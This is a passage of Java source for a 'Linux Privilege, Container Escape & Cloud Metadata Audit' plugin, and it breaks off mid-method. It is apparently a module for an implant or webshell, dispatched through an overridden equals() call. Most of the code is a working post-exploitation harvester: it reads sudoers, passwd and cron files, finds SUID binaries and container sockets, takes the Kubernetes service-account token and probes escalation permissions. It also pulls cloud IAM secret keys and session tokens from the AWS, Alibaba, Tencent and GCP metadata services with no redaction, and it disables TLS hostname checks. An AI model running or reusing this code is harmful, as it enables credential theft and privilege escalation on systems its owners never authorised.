import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Array;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.URL;
import java.security.KeyStore;
import java.security.cert.Certificate;
import java.security.cert.CertificateFactory;
import java.util.ArrayList;
import java.util.Collection;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSession;
import javax.net.ssl.SSLSocketFactory;
import javax.net.ssl.TrustManagerFactory;

/**
 * Linux Privilege, Container Escape & Cloud Metadata Audit Plugin (linux.priv_audit v1.0.0).
 * Compiles to a SINGLE .class file (Java 1.5 major 49.0, zero inner/anonymous classes, zero lambdas).
 * Full-Visibility / No-Redaction: returns all tokens, sudoers, certificates, and IMDS secrets verbatim.
 */
public final class LinuxPrivAuditPlugin implements HostnameVerifier {

    private static final int DEFAULT_TIMEOUT_MS = 8000;
    private static final int MAX_TIMEOUT_MS = 25000;
    private static final int MAX_SMALL_FILE_BYTES = 256 * 1024;
    private static final int MAX_DIR_ENTRIES = 2000;
    private static final int IMDS_CONNECT_TIMEOUT_MS = 800;
    private static final int IMDS_READ_TIMEOUT_MS = 1200;
    private static final int K8S_CONNECT_TIMEOUT_MS = 2500;
    private static final int K8S_READ_TIMEOUT_MS = 4500;

    private static final Method FILE_TO_PATH;
    private static final Method FILES_GET_ATTRIBUTE;
    private static final Object EMPTY_LINK_OPTS;

    static {
        Method f2p = null;
        Method getAttr = null;
        Object emptyOpts = null;
        try {
            Class pathCls = Class.forName("java.nio.file.Path");
            Class filesCls = Class.forName("java.nio.file.Files");
            Class linkOptCls = Class.forName("java.nio.file.LinkOption");
            Object opts = Array.newInstance(linkOptCls, 0);
            f2p = File.class.getMethod("toPath", new Class[0]);
            getAttr = filesCls.getMethod("getAttribute", new Class[]{pathCls, String.class, opts.getClass()});
            emptyOpts = opts;
        } catch (Throwable ignored) {}
        FILE_TO_PATH = f2p;
        FILES_GET_ATTRIBUTE = getAttr;
        EMPTY_LINK_OPTS = emptyOpts;
    }

    public boolean verify(String hostname, SSLSession session) {
        return true;
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String op = (String) ctx[0];
        if ("close".equals(op)) return true;
        if (!"exec".equals(op) || ctx.length < 3) return false;
        if (!(ctx[1] instanceof Map) || !(ctx[2] instanceof Map)) return false;

        Map args = (Map) ctx[1];
        Map out = (Map) ctx[2];
        try {
            runAudit(args, out);
        } catch (Throwable t) {
            setErr(out, "exec_failed", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        }
        return true;
    }

    private static void runAudit(Map args, Map out) {
        long t0 = System.currentTimeMillis();
        String action = argStr(args, "action", "all").trim().toLowerCase(Locale.ENGLISH);
        if (action.length() == 0) action = "all";
        if (!"all".equals(action) && !"capabilities".equals(action) && !"mounts".equals(action)
                && !"suid_sudo".equals(action) && !"k8s_rbac".equals(action) && !"cloud_imds".equals(action)) {
            setErr(out, "invalid_action", "unsupported linux.priv_audit action: " + action);
            return;
        }

        int timeoutMs = argInt(args, "timeout_ms", DEFAULT_TIMEOUT_MS);
        if (timeoutMs < 1000) timeoutMs = 1000;
        if (timeoutMs > MAX_TIMEOUT_MS) timeoutMs = MAX_TIMEOUT_MS;
        long deadline = t0 + (long) timeoutMs;

        boolean probeK8s = !"0".equals(argStr(args, "probe_k8s_api", "1").trim()) && !"false".equalsIgnoreCase(argStr(args, "probe_k8s_api", "1").trim());
        boolean probeImds = !"0".equals(argStr(args, "probe_imds", "1").trim()) && !"false".equalsIgnoreCase(argStr(args, "probe_imds", "1").trim());
        String checksRaw = argStr(args, "checks", "").trim().toLowerCase(Locale.ENGLISH);

        List checks = resolveChecks(action, checksRaw);
        List warnings = new ArrayList();

        StringBuffer sb = new StringBuffer(4096);
        sb.append('{');
        kvStr(sb, "action", action, false);
        sb.append(",\"checks\":");
        jStrArr(sb, checks);

        if (checks.contains("capabilities")) {
            sb.append(",\"capabilities\":");
            appendCapabilitiesJson(sb);
        }
        if (checks.contains("mounts")) {
            sb.append(",\"mounts\":");
            appendMountsJson(sb);
        }
        if (checks.contains("suid_sudo")) {
            sb.append(",\"suid_sudo\":");
            appendSuidSudoJson(sb, deadline, warnings);
        }
        if (checks.contains("k8s_rbac")) {
            sb.append(",\"k8s_rbac\":");
            appendK8sRbacJson(sb, args, probeK8s, deadline, warnings);
        }
        if (checks.contains("cloud_imds")) {
            sb.append(",\"cloud_imds\":");
            appendCloudImdsJson(sb, args, probeImds, deadline, warnings);
        }

        long dur = System.currentTimeMillis() - t0;
        sb.append(",\"duration_ms\":").append(dur);
        sb.append(",\"warnings\":");
        jStrArr(sb, warnings);
        sb.append('}');

        out.put("ok", "1");
        out.put("action", action);
        out.put("data", utf8Bytes(sb.toString()));
    }

    private static List resolveChecks(String action, String checksRaw) {
        List out = new ArrayList();
        if (!"all".equals(action)) {
            out.add(action);
            return out;
        }
        if (checksRaw.length() > 0) {
            String[] parts = checksRaw.split(",");
            for (int i = 0; i < parts.length; i++) {
                String c = parts[i].trim();
                if (("capabilities".equals(c) || "mounts".equals(c) || "suid_sudo".equals(c)
                        || "k8s_rbac".equals(c) || "cloud_imds".equals(c)) && !out.contains(c)) {
                    out.add(c);
                }
            }
            if (!out.isEmpty()) return out;
        }
        out.add("capabilities");
        out.add("mounts");
        out.add("suid_sudo");
        out.add("k8s_rbac");
        out.add("cloud_imds");
        return out;
    }

    // ==================== 1. Capabilities ====================

    private static void appendCapabilitiesJson(StringBuffer sb) {
        String selfStatus = readFileText("/proc/self/status", MAX_SMALL_FILE_BYTES);
        String cgroupSelf = readFileText("/proc/self/cgroup", MAX_SMALL_FILE_BYTES);
        String cgroupPid1 = readFileText("/proc/1/cgroup", MAX_SMALL_FILE_BYTES);
        boolean dockerenv = new File("/.dockerenv").exists();
        boolean containerenv = new File("/run/.containerenv").exists();
        String apparmor = readFileText("/proc/self/attr/current", 4096);

        sb.append('{');
        kvStr(sb, "self_status", selfStatus != null ? selfStatus : "", false);
        kvStr(sb, "cgroup_self", cgroupSelf != null ? cgroupSelf : "", true);
        kvStr(sb, "cgroup_pid1", cgroupPid1 != null ? cgroupPid1 : "", true);
        sb.append(",\"dockerenv\":").append(dockerenv);
        sb.append(",\"containerenv\":").append(containerenv);
        kvStr(sb, "apparmor_current", apparmor != null ? apparmor.trim() : "", true);
        sb.append('}');
    }

    // ==================== 2. Mounts & Container Runtime Sockets ====================

    private static void appendMountsJson(StringBuffer sb) {
        String mountinfo = readFileText("/proc/self/mountinfo", MAX_SMALL_FILE_BYTES);
        if (mountinfo == null || mountinfo.length() == 0) {
            mountinfo = readFileText("/proc/mounts", MAX_SMALL_FILE_BYTES);
        }

        String[][] sockDefs = new String[][]{
            {"/var/run/docker.sock", "docker"},
            {"/run/docker.sock", "docker"},
            {"/run/containerd/containerd.sock", "containerd"},
            {"/var/run/containerd/containerd.sock", "containerd"},
            {"/var/run/crio/crio.sock", "crio"},
            {"/run/crio/crio.sock", "crio"},
            {"/var/run/podman/podman.sock", "podman"},
            {"/run/podman/podman.sock", "podman"},
            {"/var/run/cri-dockerd.sock", "cri-dockerd"}
        };

        int devCount = 0;
        try {
            File devDir = new File("/dev");
            String[] entries = devDir.list();
            if (entries != null) devCount = entries.length;
        } catch (Throwable ignored) {}

        boolean releaseAgentWritable = checkCgroupReleaseAgentWritable();

        sb.append('{');
        kvStr(sb, "mountinfo", mountinfo != null ? mountinfo : "", false);
        sb.append(",\"sockets\":[");
        for (int i = 0; i < sockDefs.length; i++) {
            if (i > 0) sb.append(',');
            String p = sockDefs[i][0];
            String kind = sockDefs[i][1];
            File f = new File(p);
            boolean exists = false, readable = false, writable = false;
            try { exists = f.exists(); } catch (Throwable ignored) {}
            if (exists) {
                try { readable = f.canRead(); } catch (Throwable ignored) {}
                try { writable = f.canWrite(); } catch (Throwable ignored) {}
            }
            sb.append('{');
            kvStr(sb, "path", p, false);
            sb.append(",\"exists\":").append(exists);
            sb.append(",\"readable\":").append(readable);
            sb.append(",\"writable\":").append(writable);
            kvStr(sb, "kind", kind, true);
            sb.append('}');
        }
        sb.append(']');
        sb.append(",\"dev_entries_count\":").append(devCount);
        sb.append(",\"cgroup_release_agent_writable\":").append(releaseAgentWritable);
        sb.append('}');
    }

    private static boolean checkCgroupReleaseAgentWritable() {
        try {
            File rootRa = new File("/sys/fs/cgroup/release_agent");
            if (rootRa.exists() && rootRa.canWrite()) return true;
            File cgDir = new File("/sys/fs/cgroup");
            if (cgDir.isDirectory()) {
                File[] subs = cgDir.listFiles();
                if (subs != null) {
                    for (int i = 0; i < subs.length; i++) {
                        if (subs[i].isDirectory()) {
                            File ra = new File(subs[i], "release_agent");
                            if (ra.exists() && ra.canWrite()) return true;
                        }
                    }
                }
            }
        } catch (Throwable ignored) {}
        return false;
    }

    // ==================== 3. SUID/SGID & Sudoers ====================

    private static void appendSuidSudoJson(StringBuffer sb, long deadline, List warnings) {
        List suidItems = new ArrayList();
        List sgidItems = new ArrayList();
        if (FILE_TO_PATH != null && FILES_GET_ATTRIBUTE != null) {
            String[] dirs = new String[]{"/bin", "/usr/bin", "/sbin", "/usr/sbin", "/usr/local/bin", "/usr/local/sbin"};
            for (int d = 0; d < dirs.length; d++) {
                if (System.currentTimeMillis() >= deadline) {
                    warnings.add("suid_sudo:scan_deadline_reached");
                    break;
                }
                scanDirSuidSgid(new File(dirs[d]), suidItems, sgidItems, deadline);
            }
        } else {
            warnings.add("suid_sudo:unix_mode_unavailable");
        }

        List sudoersFiles = new ArrayList();
        collectReadableTextFile(new File("/etc/sudoers"), sudoersFiles);
        collectDirTextFiles(new File("/etc/sudoers.d"), sudoersFiles);

        String passwdRaw = readFileText("/etc/passwd", MAX_SMALL_FILE_BYTES);

        List cronFiles = new ArrayList();
        collectReadableTextFile(new File("/etc/crontab"), cronFiles);
        collectDirTextFiles(new File("/etc/cron.d"), cronFiles);

        String preload = readFileText("/etc/ld.so.preload", MAX_SMALL_FILE_BYTES);

        sb.append('{');
        sb.append("\"suid_files\":");
        appendModeEntryArr(sb, suidItems);
        sb.append(",\"sgid_files\":");
        appendModeEntryArr(sb, sgidItems);
        sb.append(",\"sudoers\":");
        appendFileContentArr(sb, sudoersFiles);
        kvStr(sb, "passwd_raw", passwdRaw != null ? passwdRaw : "", true);
        sb.append(",\"cron_files\":");
        appendFileContentArr(sb, cronFiles);
        kvStr(sb, "ld_so_preload", preload != null ? preload : "", true);
        sb.append('}');
    }

    private static void scanDirSuidSgid(File dir, List suidItems, List sgidItems, long deadline) {
        if (dir == null || !dir.isDirectory()) return;
        File[] children = dir.listFiles();
        if (children == null) return;
        int limit = children.length < MAX_DIR_ENTRIES ? children.length : MAX_DIR_ENTRIES;
        for (int i = 0; i < limit; i++) {
            if ((i & 63) == 0 && System.currentTimeMillis() >= deadline) break;
            File f = children[i];
            try {
                if (!f.isFile()) continue;
                Object pathObj = FILE_TO_PATH.invoke(f, new Object[0]);
                Object modeObj = FILES_GET_ATTRIBUTE.invoke(null, new Object[]{pathObj, "unix:mode", EMPTY_LINK_OPTS});
                if (!(modeObj instanceof Integer)) continue;
                int mode = ((Integer) modeObj).intValue();
                boolean isSuid = (mode & 04000) != 0;
                boolean isSgid = (mode & 02000) != 0;
                if (!isSuid && !isSgid) continue;
                String octal = toOctal4(mode & 07777);
                long size = f.length();
                if (isSuid) {
                    suidItems.add(new Object[]{f.getPath(), octal, new Long(size), isSgid ? "suid_sgid" : "suid"});
                }
                if (isSgid) {
                    sgidItems.add(new Object[]{f.getPath(), octal, new Long(size), isSuid ? "suid_sgid" : "sgid"});
                }
            } catch (Throwable ignored) {}
        }
    }

    private static void collectReadableTextFile(File f, List out) {
        if (f == null || !f.isFile() || !f.canRead()) return;
        String content = readFileText(f.getPath(), MAX_SMALL_FILE_BYTES);
        if (content != null) out.add(new String[]{f.getPath(), content});
    }

    private static void collectDirTextFiles(File dir, List out) {
        if (dir == null || !dir.isDirectory()) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (int i = 0; i < files.length; i++) {
            if (files[i].isFile() && files[i].canRead()) {
                collectReadableTextFile(files[i], out);
            }
        }
    }

    private static void appendModeEntryArr(StringBuffer sb, List items) {
        sb.append('[');
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) sb.append(',');
            Object[] row = (Object[]) items.get(i);
            sb.append('{');
            kvStr(sb, "path", (String) row[0], false);
            kvStr(sb, "mode_octal", (String) row[1], true);
            sb.append(",\"size\":").append(((Long) row[2]).longValue());
            kvStr(sb, "kind", (String) row[3], true);
            sb.append('}');
        }
        sb.append(']');
    }

    private static void appendFileContentArr(StringBuffer sb, List items) {
        sb.append('[');
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) sb.append(',');
            String[] row = (String[]) items.get(i);
            sb.append('{');
            kvStr(sb, "path", row[0], false);
            kvStr(sb, "content", row[1], true);
            sb.append('}');
        }
        sb.append(']');
    }

    // ==================== 4. Kubernetes ServiceAccount & RBAC ====================

    private static void appendK8sRbacJson(StringBuffer sb, Map args, boolean probeApi, long deadline, List warnings) {
        String saDir = argStr(args, "k8s_sa_dir", "/var/run/secrets/kubernetes.io/serviceaccount").trim();
        if (saDir.length() == 0) saDir = "/var/run/secrets/kubernetes.io/serviceaccount";

        String svcHost = argStr(args, "k8s_service_host", safeEnv("KUBERNETES_SERVICE_HOST", "")).trim();
        String svcPort = argStr(args, "k8s_service_port", safeEnv("KUBERNETES_SERVICE_PORT", "")).trim();
        String token = readFileText(saDir + File.separator + "token", MAX_SMALL_FILE_BYTES);
        String ns = readFileText(saDir + File.separator + "namespace", 4096);
        String caPem = readFileText(saDir + File.separator + "ca.crt", MAX_SMALL_FILE_BYTES);
        if (token != null) token = token.trim();
        else token = "";
        if (ns != null) ns = ns.trim();
        else ns = "";
        if (caPem == null) caPem = "";

        String overrideUrl = argStr(args, "k8s_api_url", "").trim();
        boolean detected = token.length() > 0 || (svcHost.length() > 0 && svcPort.length() > 0) || overrideUrl.length() > 0;

        String clusterVer = "";
        String rulesReviewRaw = "";
        List accessChecks = new ArrayList();
        String errorStr = "";

        if (detected && probeApi && token.length() > 0 && System.currentTimeMillis() < deadline) {
            String baseUrl = overrideUrl;
            if (baseUrl.length() == 0 && svcHost.length() > 0) {
                String p = svcPort.length() > 0 ? svcPort : "443";
                baseUrl = "https://" + (svcHost.indexOf(':') >= 0 && !svcHost.startsWith("[") ? ("[" + svcHost + "]") : svcHost) + ":" + p;
            }
            while (baseUrl.endsWith("/")) baseUrl = baseUrl.substring(0, baseUrl.length() - 1);

            if (baseUrl.length() > 0) {
                try {
                    SSLSocketFactory sf = buildPemSslSocketFactory(caPem, warnings);
                    Map headers = new LinkedHashMap();
                    headers.put("Authorization", "Bearer " + token);
                    headers.put("Accept", "application/json");

                    Object[] verResp = doHttp("GET", baseUrl + "/version", headers, null, sf, K8S_CONNECT_TIMEOUT_MS, K8S_READ_TIMEOUT_MS);
                    int verCode = ((Integer) verResp[0]).intValue();
                    if (verCode >= 200 && verCode < 500) {
                        clusterVer = (String) verResp[1];
                    }

                    String effNs = ns.length() > 0 ? ns : "default";
                    String rulesReqBody = "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":" + js(effNs) + "}}";
                    Map postHeaders = new LinkedHashMap(headers);
                    postHeaders.put("Content-Type", "application/json");
                    Object[] rrResp = doHttp("POST", baseUrl + "/apis/authorization.k8s.io/v1/selfsubjectrulesreviews", postHeaders, utf8Bytes(rulesReqBody), sf, K8S_CONNECT_TIMEOUT_MS, K8S_READ_TIMEOUT_MS);
                    rulesReviewRaw = (String) rrResp[1];

                    String[][] probeRules = new String[][]{
                        {"create", "pods", "", effNs, "exec"},
                        {"create", "pods", "", effNs, ""},
                        {"get", "secrets", "", effNs, ""},
                        {"list", "secrets", "", effNs, ""},
                        {"get", "nodes", "", "", "proxy"},
                        {"escalate", "clusterroles", "rbac.authorization.k8s.io", "", ""},
                        {"bind", "clusterroles", "rbac.authorization.k8s.io", "", ""}
                    };
                    for (int i = 0; i < probeRules.length; i++) {
                        if (System.currentTimeMillis() >= deadline) {
                            warnings.add("k8s_rbac:deadline_reached");
                            break;
                        }
                        String verb = probeRules[i][0];
                        String res = probeRules[i][1];
                        String grp = probeRules[i][2];
                        String pNs = probeRules[i][3];
                        String subRes = probeRules[i][4];
                        String dispRes = subRes.length() > 0 ? (res + "/" + subRes) : res;

                        StringBuffer ssar = new StringBuffer();
                        ssar.append("{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectAccessReview\",\"spec\":{\"resourceAttributes\":{");
                        kvStr(ssar, "verb", verb, false);
                        kvStr(ssar, "resource", res, true);
                        if (subRes.length() > 0) kvStr(ssar, "subresource", subRes, true);
                        if (grp.length() > 0) kvStr(ssar, "group", grp, true);
                        if (pNs.length() > 0) kvStr(ssar, "namespace", pNs, true);
                        ssar.append("}}}");

                        boolean allowed = false;
                        String reason = "";
                        try {
                            Object[] acResp = doHttp("POST", baseUrl + "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews",
                                    postHeaders, utf8Bytes(ssar.toString()), sf, K8S_CONNECT_TIMEOUT_MS, K8S_READ_TIMEOUT_MS);
                            String acBody = (String) acResp[1];
                            allowed = extractJsonBool(acBody, "allowed");
                            reason = extractJsonStr(acBody, "reason");
                            if (reason.length() == 0 && ((Integer) acResp[0]).intValue() >= 400) {
                                reason = "http_" + acResp[0];
                            }
                        } catch (Throwable t) {
                            reason = t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage());
                        }
                        accessChecks.add(new Object[]{verb, dispRes, grp, pNs, Boolean.valueOf(allowed), reason});
                    }
                } catch (Throwable t) {
                    errorStr = t.getClass().getName() + ": " + String.valueOf(t.getMessage());
                }
            }
        }

        sb.append('{');
        sb.append("\"detected\":").append(detected);
        kvStr(sb, "service_host", svcHost, true);
        kvStr(sb, "service_port", svcPort, true);
        kvStr(sb, "namespace", ns, true);
        kvStr(sb, "token", token, true);
        kvStr(sb, "ca_cert_pem", caPem, true);
        kvStr(sb, "cluster_version", clusterVer, true);
        kvStr(sb, "rules_review_raw", rulesReviewRaw, true);
        sb.append(",\"access_checks\":[");
        for (int i = 0; i < accessChecks.size(); i++) {
            if (i > 0) sb.append(',');
            Object[] row = (Object[]) accessChecks.get(i);
            sb.append('{');
            kvStr(sb, "verb", (String) row[0], false);
            kvStr(sb, "resource", (String) row[1], true);
            kvStr(sb, "group", (String) row[2], true);
            kvStr(sb, "namespace", (String) row[3], true);
            sb.append(",\"allowed\":").append(Boolean.TRUE.equals(row[4]));
            kvStr(sb, "reason", (String) row[5], true);
            sb.append('}');
        }
        sb.append(']');
        kvStr(sb, "error", errorStr, true);
        sb.append('}');
    }

    private static SSLSocketFactory buildPemSslSocketFactory(String caPem, List warnings) {
        if (caPem == null || caPem.trim().length() == 0) return null;
        try {
            CertificateFactory cf = CertificateFactory.getInstance("X.509");
            Collection certs = cf.generateCertificates(new ByteArrayInputStream(utf8Bytes(caPem)));
            if (certs == null || certs.isEmpty()) return null;
            KeyStore ks = KeyStore.getInstance(KeyStore.getDefaultType());
            ks.load(null, null);
            int idx = 0;
            for (Iterator it = certs.iterator(); it.hasNext();) {
                Certificate c = (Certificate) it.next();
                ks.setCertificateEntry("k8s-ca-" + (idx++), c);
            }
            TrustManagerFactory tmf = TrustManagerFactory.getInstance(TrustManagerFactory.getDefaultAlgorithm());
            tmf.init(ks);
            SSLContext sc = SSLContext.getInstance("TLS");
            sc.init(null, tmf.getTrustManagers(), null);
            return sc.getSocketFactory();
        } catch (Throwable t) {
            warnings.add("k8s_ca_parse:" + t.getClass().getSimpleName());
            return null;
        }
    }

    // ==================== 5. Cloud IMDSv1 / IMDSv2 ====================

    private static void appendCloudImdsJson(StringBuffer sb, Map args, boolean probeImds, long deadline, List warnings) {
        sb.append('[');
        if (!probeImds) {
            sb.append(']');
            return;
        }

        String overrideImds = argStr(args, "imds_url", "").trim();
        while (overrideImds.endsWith("/")) overrideImds = overrideImds.substring(0, overrideImds.length() - 1);

        List entries = new ArrayList();
        if (overrideImds.length() > 0) {
            entries.add(probeAwsImds(overrideImds, deadline));
        } else {
            if (System.currentTimeMillis() < deadline) entries.add(probeAwsImds("http://169.254.169.254", deadline));
            if (System.currentTimeMillis() < deadline) entries.add(probeAlibabaImds(deadline));
            if (System.currentTimeMillis() < deadline) entries.add(probeTencentImds(deadline));
            if (System.currentTimeMillis() < deadline) entries.add(probeGcpImds(deadline));
            if (System.currentTimeMillis() < deadline) entries.add(probeAzureImds(deadline));
            if (System.currentTimeMillis() < deadline) entries.add(probeOciImds(deadline));
        }

        for (int i = 0; i < entries.size(); i++) {
            if (i > 0) sb.append(',');
            appendImdsEntry(sb, (Map) entries.get(i));
        }
        sb.append(']');
    }

    private static Map newImdsEntry(String provider, String version) {
        Map m = new LinkedHashMap();
        m.put("provider", provider);
        m.put("version", version);
        m.put("reachable", Boolean.FALSE);
        m.put("role_name", "");
        m.put("access_key_id", "");
        m.put("secret_access_key", "");
        m.put("session_token", "");
        m.put("expiration", "");
        m.put("instance_id", "");
        m.put("user_data", "");
        m.put("raw_responses", new LinkedHashMap());
        m.put("error", "");
        return m;
    }

    private static Map probeAwsImds(String baseUrl, long deadline) {
        Map e = newImdsEntry("aws", "v2");
        Map raw = (Map) e.get("raw_responses");
        try {
            Map tokHeaders = new LinkedHashMap();
            tokHeaders.put("X-aws-ec2-metadata-token-ttl-seconds", "21600");
            Map getHeaders = new LinkedHashMap();
            try {
                Object[] tokResp = doHttp("PUT", baseUrl + "/latest/api/token", tokHeaders, new byte[0], null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                int code = ((Integer) tokResp[0]).intValue();
                String body = (String) tokResp[1];
                if (code == 200 && body != null && body.trim().length() > 0) {
                    getHeaders.put("X-aws-ec2-metadata-token", body.trim());
                    e.put("version", "v2");
                    e.put("reachable", Boolean.TRUE);
                } else {
                    e.put("version", "v1");
                }
            } catch (Throwable t) {
                e.put("version", "v1");
            }

            Object[] idResp = doHttp("GET", baseUrl + "/latest/meta-data/instance-id", getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
            if (((Integer) idResp[0]).intValue() == 200) {
                e.put("reachable", Boolean.TRUE);
                String iid = ((String) idResp[1]).trim();
                e.put("instance_id", iid);
                raw.put("instance_id", iid);
            }

            if (System.currentTimeMillis() < deadline) {
                Object[] rolesResp = doHttp("GET", baseUrl + "/latest/meta-data/iam/security-credentials/", getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                if (((Integer) rolesResp[0]).intValue() == 200) {
                    e.put("reachable", Boolean.TRUE);
                    String rolesRaw = ((String) rolesResp[1]).trim();
                    raw.put("iam_roles", rolesRaw);
                    String role = firstNonEmptyLine(rolesRaw);
                    if (role.length() > 0) {
                        e.put("role_name", role);
                        Object[] credResp = doHttp("GET", baseUrl + "/latest/meta-data/iam/security-credentials/" + role, getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                        if (((Integer) credResp[0]).intValue() == 200) {
                            String credBody = (String) credResp[1];
                            raw.put("iam_credentials", credBody);
                            e.put("access_key_id", extractJsonStr(credBody, "AccessKeyId"));
                            e.put("secret_access_key", extractJsonStr(credBody, "SecretAccessKey"));
                            e.put("session_token", extractJsonStr(credBody, "Token"));
                            e.put("expiration", extractJsonStr(credBody, "Expiration"));
                        }
                    }
                }
            }

            if (System.currentTimeMillis() < deadline) {
                try {
                    Object[] udResp = doHttp("GET", baseUrl + "/latest/user-data", getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                    if (((Integer) udResp[0]).intValue() == 200) {
                        e.put("user_data", (String) udResp[1]);
                        raw.put("user_data", (String) udResp[1]);
                    }
                } catch (Throwable ignored) {}
            }
        } catch (Throwable t) {
            e.put("error", t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage()));
        }
        return e;
    }

    private static Map probeAlibabaImds(long deadline) {
        Map e = newImdsEntry("alibaba", "v2");
        Map raw = (Map) e.get("raw_responses");
        String baseUrl = "http://100.100.100.200";
        try {
            Map tokHeaders = new LinkedHashMap();
            tokHeaders.put("X-aliyun-ecs-metadata-token-ttl-seconds", "21600");
            Map getHeaders = new LinkedHashMap();
            try {
                Object[] tokResp = doHttp("PUT", baseUrl + "/latest/api/token", tokHeaders, new byte[0], null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                if (((Integer) tokResp[0]).intValue() == 200 && ((String) tokResp[1]).trim().length() > 0) {
                    getHeaders.put("X-aliyun-ecs-metadata-token", ((String) tokResp[1]).trim());
                    e.put("reachable", Boolean.TRUE);
                } else {
                    e.put("version", "v1");
                }
            } catch (Throwable t) {
                e.put("version", "v1");
            }

            Object[] idResp = doHttp("GET", baseUrl + "/latest/meta-data/instance-id", getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
            if (((Integer) idResp[0]).intValue() == 200) {
                e.put("reachable", Boolean.TRUE);
                String iid = ((String) idResp[1]).trim();
                e.put("instance_id", iid);
                raw.put("instance_id", iid);
            }
            if (System.currentTimeMillis() < deadline) {
                Object[] rolesResp = doHttp("GET", baseUrl + "/latest/meta-data/ram/security-credentials/", getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                if (((Integer) rolesResp[0]).intValue() == 200) {
                    e.put("reachable", Boolean.TRUE);
                    String role = firstNonEmptyLine(((String) rolesResp[1]).trim());
                    raw.put("ram_roles", (String) rolesResp[1]);
                    if (role.length() > 0) {
                        e.put("role_name", role);
                        Object[] credResp = doHttp("GET", baseUrl + "/latest/meta-data/ram/security-credentials/" + role, getHeaders, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                        if (((Integer) credResp[0]).intValue() == 200) {
                            String credBody = (String) credResp[1];
                            raw.put("ram_credentials", credBody);
                            e.put("access_key_id", extractJsonStr(credBody, "AccessKeyId"));
                            e.put("secret_access_key", extractJsonStr(credBody, "AccessKeySecret"));
                            e.put("session_token", extractJsonStr(credBody, "SecurityToken"));
                            e.put("expiration", extractJsonStr(credBody, "Expiration"));
                        }
                    }
                }
            }
        } catch (Throwable t) {
            e.put("error", t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage()));
        }
        return e;
    }

    private static Map probeTencentImds(long deadline) {
        Map e = newImdsEntry("tencent", "v1");
        Map raw = (Map) e.get("raw_responses");
        String baseUrl = "http://metadata.tencentyun.com";
        try {
            Object[] idResp = doHttp("GET", baseUrl + "/latest/meta-data/instance-id", null, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
            if (((Integer) idResp[0]).intValue() == 200) {
                e.put("reachable", Boolean.TRUE);
                e.put("instance_id", ((String) idResp[1]).trim());
                raw.put("instance_id", ((String) idResp[1]).trim());
            }
            if (System.currentTimeMillis() < deadline) {
                Object[] rolesResp = doHttp("GET", baseUrl + "/latest/meta-data/cam/security-credentials/", null, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                if (((Integer) rolesResp[0]).intValue() == 200) {
                    e.put("reachable", Boolean.TRUE);
                    String role = firstNonEmptyLine(((String) rolesResp[1]).trim());
                    raw.put("cam_roles", (String) rolesResp[1]);
                    if (role.length() > 0) {
                        e.put("role_name", role);
                        Object[] credResp = doHttp("GET", baseUrl + "/latest/meta-data/cam/security-credentials/" + role, null, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                        if (((Integer) credResp[0]).intValue() == 200) {
                            String credBody = (String) credResp[1];
                            raw.put("cam_credentials", credBody);
                            e.put("access_key_id", extractJsonStr(credBody, "TmpSecretId"));
                            e.put("secret_access_key", extractJsonStr(credBody, "TmpSecretKey"));
                            e.put("session_token", extractJsonStr(credBody, "Token"));
                            e.put("expiration", extractJsonStr(credBody, "ExpiredTime"));
                        }
                    }
                }
            }
        } catch (Throwable t) {
            e.put("error", t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage()));
        }
        return e;
    }

    private static Map probeGcpImds(long deadline) {
        Map e = newImdsEntry("gcp", "v1");
        Map raw = (Map) e.get("raw_responses");
        String baseUrl = "http://metadata.google.internal/computeMetadata/v1";
        Map h = new LinkedHashMap();
        h.put("Metadata-Flavor", "Google");
        try {
            Object[] idResp = doHttp("GET", baseUrl + "/instance/id", h, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
            if (((Integer) idResp[0]).intValue() == 200) {
                e.put("reachable", Boolean.TRUE);
                e.put("instance_id", ((String) idResp[1]).trim());
                raw.put("instance_id", ((String) idResp[1]).trim());
            }
            if (System.currentTimeMillis() < deadline) {
                Object[] tokResp = doHttp("GET", baseUrl + "/instance/service-accounts/default/token", h, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                if (((Integer) tokResp[0]).intValue() == 200) {
                    e.put("reachable", Boolean.TRUE);
                    String body = (String) tokResp[1];
